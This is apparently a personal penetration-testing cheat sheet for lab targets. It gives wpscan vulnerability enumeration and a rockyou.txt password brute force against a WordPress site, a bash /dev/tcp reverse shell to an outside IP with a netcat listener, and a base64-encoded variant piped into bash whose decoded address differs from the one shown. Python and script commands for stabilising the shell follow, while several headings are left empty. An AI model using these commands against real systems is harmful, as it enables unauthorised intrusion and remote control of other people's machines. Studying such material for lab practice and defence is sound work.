

# Initial Access

### Fuzzing

**Fuzzing directories**

### Known exploit

### File upload

### LFI (Local File Inclusion)

### Wordpress

**what to check**

```
1. Themes with known vulnerabilities

2. Plugins with known vulnerabilities

3. Brute Force Login Page

4. Remote code execution via the theme editor
```
**Enumerate vulnerable Theme and Plugin**

```
wpscan --url http://10.10.207.150/blog/ -e vp,u
```

**Brute Force Login Page**

```
wpscan --url http://10.10.207.150/blog/ --usernames admin --passwords rockyou.txt --max-threads 50
```





# Windows basic enumeration

### List users

```
net user
```

# Linux basic enumeration

### Reverse Shells

##### bash

Before using it in web request, convert it into base64, ensuring there is no special characters (+ or =), just by adding some exrta spcace here or there can remove them
```
bash -c 'bash  -i >& /dev/tcp/10.10.10.112/9000 0>&1
```
```
echo -n "bash -c 'bash  -i >& /dev/tcp/10.10.10.112/9000 0>&1' " | base64
```
You can cross verify by listening on you machine first , and then running p ayload on another terminal
```
nc -nlvp 9000
```
```
echo YmFzaCAtYyAnYmFzaCAgLWkgPiYgL2Rldi90Y3AvMTkyLjE2OC4yOS4yMTEvOTAwMCAwPiYxJyAg | base64 -d | bash
```

You can cross verify by listening on you machine first , and then running p ayload on another terminal

### Stabalize shell

#### with Python

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
OR
```
python3 -c 'import pty; pty.spawn("/bin/sh")'
```
Then
```
stty raw -echo; fg
```
`stty raw -echo` disables annoying input buffering issues.
`fg` brings the shell back to the foreground after stopping it with Ctrl+Z

#### without Python

```
Using script -qc bash /dev/null (A Better Option)
```
script -qc bash /dev/null
```
If bash is available:
```
/bin/bash -i
```
If sh is available:
```
/bin/sh -i
```

### SQL Injection

